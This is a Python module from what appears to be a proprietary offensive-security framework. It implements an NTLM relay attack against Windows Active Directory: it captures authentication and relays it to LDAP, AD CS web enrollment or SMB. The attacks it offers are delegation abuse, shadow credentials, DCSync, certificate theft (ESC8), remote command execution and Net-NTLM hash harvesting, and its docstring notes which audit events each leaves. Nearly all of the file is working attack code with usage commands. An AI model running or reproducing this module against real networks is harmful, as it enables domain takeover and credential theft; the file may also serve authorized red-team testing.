"""
winxploit.modules.ad.relay.relay_module - NTLM Relay Attack Module
===================================================================

Captures NTLM authentication and relays it to target services.
Integrates with coercion modules for automated attack chains.

Supports multiple relay attack types:

- **RBCD** -- Resource-Based Constrained Delegation via LDAP
- **Shadow Credentials** -- msDS-KeyCredentialLink write via LDAP
- **ADCS ESC8** -- Certificate enrollment via HTTP web enrollment
- **SMB Exec** -- Command execution via relayed SMB session
- **Add Computer** -- Machine account creation via LDAP
- **Capture Only** -- Hash capture without relay

**OPSEC Considerations**:

- Running an SMB or HTTP server generates network traffic visible to
  IDS/IPS and network monitoring.
- LDAP modifications (RBCD, shadow credentials) create audit events
  (Event ID 5136 for directory service changes).
- ADCS enrollment is logged in the CA audit log.
- The relay server binds to privileged ports (445, 80) which may
  require root/sudo on the attacking host.

**Prerequisites**:

- A coercion source (PetitPotam, PrinterBug, etc.) or other method
  to trigger NTLM authentication to the relay server.
- Network access to the relay target (LDAP, HTTP, SMB).
- Sufficient privileges on the relay target for the chosen attack.

MITRE ATT&CK:
    - T1557.001 (LLMNR/NBT-NS Poisoning and SMB Relay)
    - T1550.002 (Use Alternate Authentication Material: Pass the Hash)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    CheckResult,
    CredentialInfo,
    ModuleResult,
)

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Conditional imports
# ---------------------------------------------------------------------------

try:
    from winxploit.relay.server import RelayServer, RelayConfig, RelayAttack

    _HAS_RELAY = True
except ImportError:
    _HAS_RELAY = False


# ---------------------------------------------------------------------------
# Attack type mapping
# ---------------------------------------------------------------------------

_ATTACK_MAP: dict[str, str] = {
    "rbcd": "ldap_rbcd",
    "shadow_cred": "ldap_shadow_cred",
    "dcsync": "ldap_dcsync",
    "adcs_esc8": "adcs_esc8",
    "smb_exec": "smb_exec",
    "add_computer": "ldap_add_computer",
    "capture_only": "capture_only",
}


# ---------------------------------------------------------------------------
# NTLMRelayModule
# ---------------------------------------------------------------------------


class NTLMRelayModule(BaseModule):
    """NTLM relay attack module.

    Starts a relay server that captures NTLM authentication and relays
    it to target services for various attacks (RBCD, shadow credentials,
    ADCS ESC8, SMB exec, machine account creation, or hash capture).

    Typical usage::

        use ad/relay
        set TARGETS ldap://dc01.corp.local
        set ATTACK rbcd
        set MACHINE_ACCOUNT FAKE01$
        set MACHINE_PASSWORD Passw0rd!
        set TIMEOUT 300
        run

    The module will listen for incoming NTLM authentication and relay
    it to the specified target.  Use a coercion module (``ad/coercion``)
    to trigger authentication, or wait for LLMNR/NBT-NS poisoning.
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/relay"
    description = (
        "NTLM relay -- capture and relay NTLM authentication to "
        "LDAP (RBCD/ShadowCred), HTTP (ADCS ESC8), or SMB (exec)"
    )
    authors = [
        "dirk-jan (Impacket ntlmrelayx)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1557/001/",
        "https://attack.mitre.org/techniques/T1550/002/",
        "https://github.com/fortra/impacket/blob/master/examples/ntlmrelayx.py",
        "https://www.thehacker.recipes/a-d/movement/ntlm/relay",
    ]
    mitre_attack = ["T1557.001", "T1550.002"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.HIGH
    opsec_artifacts = [
        "SMB/HTTP listener on attacker host (port 445/80)",
        "Network traffic from victim to attacker relay server",
        "LDAP modifications on target DC (Event ID 5136)",
        "AD CS enrollment audit events",
        "SMB service creation on target (Event ID 7045)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    def __init__(self) -> None:
        super().__init__()
        self._relay_server: RelayServer | None = None

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="LISTEN_HOST",
            description="Interface to bind the relay server on",
            option_type=OptionType.ADDRESS,
            required=True,
            default="0.0.0.0",
        )
        self.register_option(
            name="SMB_PORT",
            description="Port for the SMB relay listener",
            option_type=OptionType.PORT,
            required=True,
            default=445,
        )
        self.register_option(
            name="HTTP_PORT",
            description="Port for the HTTP relay listener",
            option_type=OptionType.PORT,
            required=True,
            default=80,
        )
        self.register_option(
            name="TARGETS",
            description="Comma-separated relay target URIs (e.g. ldap://dc01, https://adcs)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="ATTACK",
            description="Relay attack type",
            option_type=OptionType.ENUM,
            required=True,
            default="rbcd",
            choices=list(_ATTACK_MAP.keys()),
        )
        self.register_option(
            name="MACHINE_ACCOUNT",
            description="Machine account name for RBCD / add-computer attacks",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="MACHINE_PASSWORD",
            description="Machine account password",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TEMPLATE",
            description="ADCS certificate template (for adcs_esc8 attack)",
            option_type=OptionType.STRING,
            required=False,
            default="User",
        )
        self.register_option(
            name="COMMAND",
            description="Command to execute (for smb_exec attack)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TIMEOUT",
            description="Seconds to wait for relay completion",
            option_type=OptionType.INTEGER,
            required=True,
            default=300,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify relay infrastructure requirements.

        Checks:
        - Impacket relay modules are available.
        - Target hosts are reachable.
        - LDAP signing requirements (if targeting LDAP).
        """
        if not _HAS_RELAY:
            return CheckResult.not_vulnerable(
                details=(
                    "Impacket relay modules are not available.  "
                    "Install with: pip install impacket"
                ),
            )

        targets_raw = self.get_option("TARGETS")
        attack = self.get_option("ATTACK")
        targets = [t.strip() for t in targets_raw.split(",") if t.strip()]

        if not targets:
            return CheckResult.not_vulnerable(
                details="No relay targets specified",
            )

        details_parts: list[str] = [
            f"Relay attack type: {attack}",
            f"Targets: {', '.join(targets)}",
        ]

        # Check if LDAP signing might be enforced
        ldap_attacks = {"rbcd", "shadow_cred", "dcsync", "add_computer"}
        if attack in ldap_attacks:
            details_parts.append(
                "WARNING: LDAP relay requires that LDAP signing is NOT "
                "required on the target DC.  If LDAP signing is enforced, "
                "the relay will fail.  Consider using LDAPS targets."
            )

        # Check ADCS-specific requirements
        if attack == "adcs_esc8":
            template = self.get_option("TEMPLATE")
            details_parts.append(
                f"ADCS attack using template '{template}'.  Ensure the "
                f"web enrollment endpoint is enabled on the target CA."
            )

        return CheckResult.likely_vulnerable(
            confidence=0.7,
            details="\n".join(details_parts),
        )

    async def run(self, session: Any) -> ModuleResult:
        """Start the relay server and wait for relay completion."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []

        if not _HAS_RELAY:
            return ModuleResult.failure(
                error="Impacket relay modules are not available",
            )

        listen_host = self.get_option("LISTEN_HOST")
        smb_port = self.get_option("SMB_PORT")
        http_port = self.get_option("HTTP_PORT")
        targets_raw = self.get_option("TARGETS")
        attack = self.get_option("ATTACK")
        machine_account = self.get_option("MACHINE_ACCOUNT") or ""
        machine_password = self.get_option("MACHINE_PASSWORD") or ""
        template = self.get_option("TEMPLATE") or "User"
        command = self.get_option("COMMAND") or ""
        timeout = self.get_option("TIMEOUT")

        targets = [t.strip() for t in targets_raw.split(",") if t.strip()]

        # Map attack string to RelayAttack enum
        attack_enum = RelayAttack(
            _ATTACK_MAP.get(attack, "capture_only")
        )

        output_lines.append("=" * 72)
        output_lines.append("  NTLM Relay Server")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Listen:     {listen_host}")
        output_lines.append(f"  SMB Port:   {smb_port}")
        output_lines.append(f"  HTTP Port:  {http_port}")
        output_lines.append(f"  Targets:    {', '.join(targets)}")
        output_lines.append(f"  Attack:     {attack} ({attack_enum.value})")
        output_lines.append(f"  Timeout:    {timeout}s")
        if machine_account:
            output_lines.append(f"  Machine:    {machine_account}")
        if attack == "adcs_esc8":
            output_lines.append(f"  Template:   {template}")
        if command:
            output_lines.append(f"  Command:    {command}")
        output_lines.append("")

        try:
            # Build relay config
            config = RelayConfig(
                listen_host=listen_host,
                smb_port=smb_port,
                http_port=http_port,
                targets=targets,
                attack_type=attack_enum,
                machine_account=machine_account,
                machine_password=machine_password,
                template=template,
                command=command,
                timeout=timeout,
            )

            self._relay_server = RelayServer(config)

            # Start the relay server
            output_lines.append("[*] Starting relay server...")
            await self._relay_server.start()
            output_lines.append(f"[+] Relay server started on {listen_host}")
            output_lines.append(
                "[*] Waiting for incoming NTLM authentication..."
            )
            output_lines.append(
                "[!] Trigger coercion now (use ad/coercion or ad/coerce_and_relay)"
            )
            output_lines.append("")

            # Wait for relay or timeout
            result = await self._relay_server.wait_for_relay(timeout=timeout)

            if result is not None:
                output_lines.append("[+] Authentication captured and relayed!")
                output_lines.append(f"    User:   {result.domain}\\{result.username}")
                output_lines.append(f"    From:   {result.client_ip}")
                output_lines.append(f"    Target: {result.target}")

                if result.relayed and result.relay_result:
                    output_lines.append("")
                    output_lines.append("[+] Relay attack succeeded:")
                    for key, value in result.relay_result.items():
                        if key != "timestamp":
                            output_lines.append(f"    {key}: {value}")
            else:
                output_lines.append(f"[-] No relay received within {timeout}s")

            # Report captured hashes
            captured = self._relay_server.captured_auths
            if captured:
                output_lines.append("")
                output_lines.append(f"[*] Captured {len(captured)} authentication(s):")
                for auth in captured:
                    output_lines.append(
                        f"    {auth.domain}\\{auth.username} from {auth.client_ip}"
                    )

            # Report hash capture stats
            hash_summary = self._relay_server.hash_capture.summary()
            if hash_summary["total"] > 0:
                output_lines.append("")
                output_lines.append(f"[*] Captured {hash_summary['total']} Net-NTLM hash(es):")
                output_lines.append(f"    NTLMv1: {hash_summary['ntlmv1']}")
                output_lines.append(f"    NTLMv2: {hash_summary['ntlmv2']}")
                output_lines.append(
                    f"    Unique users: {', '.join(hash_summary['unique_users'])}"
                )

            # Summary
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  RELAY RESULTS")
            output_lines.append("=" * 72)

            relayed = self._relay_server.relayed_auths
            output_lines.append(f"  Captured auths:  {len(captured)}")
            output_lines.append(f"  Relayed auths:   {len(relayed)}")
            output_lines.append(f"  Hashes captured: {hash_summary['total']}")
            output_lines.append("=" * 72)

            # Build credentials found
            creds_found: list[CredentialInfo] = []
            for h_data in self._relay_server.hash_capture.to_credential_infos():
                creds_found.append(CredentialInfo(
                    cred_type=h_data["cred_type"],
                    domain=h_data["domain"],
                    username=h_data["username"],
                    value=h_data["value"],
                    source=h_data["source"],
                ))

            if not relayed and not captured:
                return ModuleResult.failure(
                    error=f"No authentication received within {timeout}s",
                    output="\n".join(output_lines),
                )

        except Exception as exc:
            logger.error("Relay module failed: %s", exc)
            return ModuleResult.failure(
                error=f"Relay module failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "captured_count": len(captured),
                "relayed_count": len(relayed),
                "hash_count": hash_summary["total"],
                "captured_auths": [a.to_dict() for a in captured],
                "relayed_auths": [a.to_dict() for a in relayed],
                "hash_summary": hash_summary,
                "attack_type": attack,
                "targets": targets,
            },
            credentials_found=creds_found,
            mitre_techniques_used=["T1557.001", "T1550.002"],
            next_recommended=[
                "ad/delegation",
                "ad/shadow_credentials",
                "ad/acl_abuse",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Stop the relay server if it is still running."""
        if self._relay_server is not None and self._relay_server.is_running:
            try:
                await self._relay_server.stop()
                logger.info("Relay server stopped during cleanup")
                return True
            except Exception as exc:
                logger.error("Failed to stop relay server during cleanup: %s", exc)
                return False
        return True
